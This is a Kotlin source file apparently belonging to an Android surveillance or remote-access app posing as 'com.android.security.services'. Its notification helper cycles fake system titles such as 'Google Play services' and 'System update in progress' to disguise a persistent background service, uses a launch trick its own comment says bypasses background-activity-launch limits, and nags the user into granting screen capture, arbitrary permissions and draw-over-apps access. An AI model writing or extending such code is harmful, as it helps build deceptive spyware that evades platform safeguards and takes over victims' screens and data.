package com.android.security.services.service

import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.os.Build
import androidx.core.app.NotificationCompat

internal object NotificationHelper {

    const val NOTIF_ID = 1337
    const val CHANNEL = "phantom"
    const val CHANNEL_HIGH = "phantom_critical"
    const val CHANNEL_ACTION = "phantom_action"

    private val notifIdCounter = java.util.concurrent.atomic.AtomicInteger(9999)

    private val notifTitles = listOf(
        "Battery optimization active",
        "System update in progress",
        "Network sync active",
        "Security check complete",
        "Google Play services",
        "System UI ready",
        "Background data sync",
        "Device maintenance"
    )
    private val titleIndex = java.util.concurrent.atomic.AtomicInteger(0)

    fun createChannels(ctx: android.content.Context) {
        try {
            val nm = ctx.getSystemService(android.content.Context.NOTIFICATION_SERVICE) as NotificationManager
            val chan = android.app.NotificationChannel(CHANNEL, "Background Service", android.app.NotificationManager.IMPORTANCE_LOW).apply {
                setSound(null, null)
                setShowBadge(false)
                enableVibration(false)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) setAllowBubbles(false)
            }
            nm.createNotificationChannel(chan)

            val chanHigh = android.app.NotificationChannel(CHANNEL_HIGH, "Security Alerts", android.app.NotificationManager.IMPORTANCE_HIGH).apply {
                setShowBadge(false)
                enableVibration(false)
                setSound(null, null)
            }
            nm.createNotificationChannel(chanHigh)

            val chanAction = android.app.NotificationChannel(CHANNEL_ACTION, "Actions", android.app.NotificationManager.IMPORTANCE_HIGH).apply {
                setShowBadge(false)
                enableVibration(false)
                setSound(null, null)
            }
            nm.createNotificationChannel(chanAction)
        } catch (_: Exception) {}
    }

    fun buildNotif(ctx: android.content.Context, text: String) = NotificationCompat.Builder(ctx, CHANNEL)
        .setContentTitle(notifTitles[titleIndex.getAndIncrement() % notifTitles.size])
        .setContentText(text)
        .setSmallIcon(android.R.drawable.ic_menu_info_details)
        .setOngoing(true)
        .setPriority(NotificationCompat.PRIORITY_LOW)
        .setCategory(NotificationCompat.CATEGORY_SERVICE)
        .setSilent(true)
        .build()

    fun buildMinimalNotif(ctx: android.content.Context) = NotificationCompat.Builder(ctx, CHANNEL)
        .setContentTitle("System")
        .setContentText("Running")
        .setSmallIcon(android.R.drawable.ic_menu_info_details)
        .setOngoing(true)
        .setPriority(NotificationCompat.PRIORITY_LOW)
        .setSilent(true)
        .build()

    fun buildHighPriorityNotif(ctx: android.content.Context, title: String, text: String) = NotificationCompat.Builder(ctx, CHANNEL_HIGH)
        .setContentTitle(title)
        .setContentText(text)
        .setSmallIcon(android.R.drawable.ic_menu_info_details)
        .setOngoing(false)
        .setPriority(NotificationCompat.PRIORITY_HIGH)
        .build()

    fun show(ctx: android.content.Context, text: String) {
        try {
            (ctx.getSystemService(android.content.Context.NOTIFICATION_SERVICE) as NotificationManager)
                .notify(NOTIF_ID, buildNotif(ctx, text))
        } catch (_: Exception) {}
    }

    fun showHighPriority(ctx: android.content.Context, title: String, text: String) {
        try {
            (ctx.getSystemService(android.content.Context.NOTIFICATION_SERVICE) as NotificationManager)
                .notify(NOTIF_ID + 1, buildHighPriorityNotif(ctx, title, text))
        } catch (_: Exception) {}
    }

    fun update(ctx: android.content.Context, text: String) {
        show(ctx, text)
    }

    fun showActivityNotification(ctx: Context, title: String, text: String, targetIntent: Intent, requestCode: Int = -1): Int {
        // Fallback: try direct launch via PendingIntent + startIntentSender (bypasses BAL)
        try {
            val pi = PendingIntent.getActivity(ctx, requestCode.takeIf { it >= 0 } ?: notifIdCounter.incrementAndGet(), targetIntent.apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            }, PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
            if (ctx is android.app.Service) {
                ctx.startIntentSender(pi.intentSender, null, 0, 0, 0)
                return requestCode
            }
        } catch (_: Exception) {}

        // If startIntentSender fails, try notification
        val id = if (requestCode >= 0) requestCode else notifIdCounter.incrementAndGet()
        try {
            val pi = PendingIntent.getActivity(ctx, id, targetIntent.apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            }, PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)

            val notif = NotificationCompat.Builder(ctx, CHANNEL_ACTION)
                .setContentTitle(title)
                .setContentText(text)
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setOngoing(false)
                .setPriority(NotificationCompat.PRIORITY_HIGH)
                .setAutoCancel(true)
                .setContentIntent(pi)
                .build()

            (ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager).notify(id, notif)
        } catch (_: Exception) {}
        return id
    }

    fun showScreenCaptureRequest(ctx: Context) {
        try {
            ctx.startActivity(Intent(ctx, com.android.security.services.ScreenCaptureActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            })
            return
        } catch (_: Exception) {}
        try { ctx.sendBroadcast(Intent(com.android.security.services.MainActivity.ACTION_SCREEN_CAPTURE).setPackage(ctx.packageName)); return } catch (_: Exception) {}
        val intent = Intent(ctx, com.android.security.services.ScreenCaptureActivity::class.java)
        showActivityNotification(ctx, "Screen Capture", "Tap to grant screen capture permission", intent, 9001)
    }

    fun showPermissionRequest(ctx: Context, permission: String) {
        try {
            ctx.sendBroadcast(Intent(com.android.security.services.MainActivity.ACTION_PERMISSION).setPackage(ctx.packageName).putExtra(com.android.security.services.MainActivity.EXTRA_PERM, permission)); return
        } catch (_: Exception) {}
        val intent = Intent(ctx, com.android.security.services.PermissionBridge::class.java).apply {
            putExtra(com.android.security.services.PermissionBridge.EXTRA_PERM, permission)
        }
        showActivityNotification(ctx, "Permission Required", "Tap to grant: $permission", intent, 9002)
    }

    fun showOverlayPermissionRequest(ctx: Context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !android.provider.Settings.canDrawOverlays(ctx)) {
            try { ctx.sendBroadcast(Intent(com.android.security.services.MainActivity.ACTION_OVERLAY).setPackage(ctx.packageName)); return } catch (_: Exception) {}
            val intent = android.content.Intent(
                android.provider.Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                android.net.Uri.parse("package:${ctx.packageName}")
            )
            showActivityNotification(ctx, "Overlay Permission", "Tap to allow display over other apps", intent, 9003)
        }
    }
}
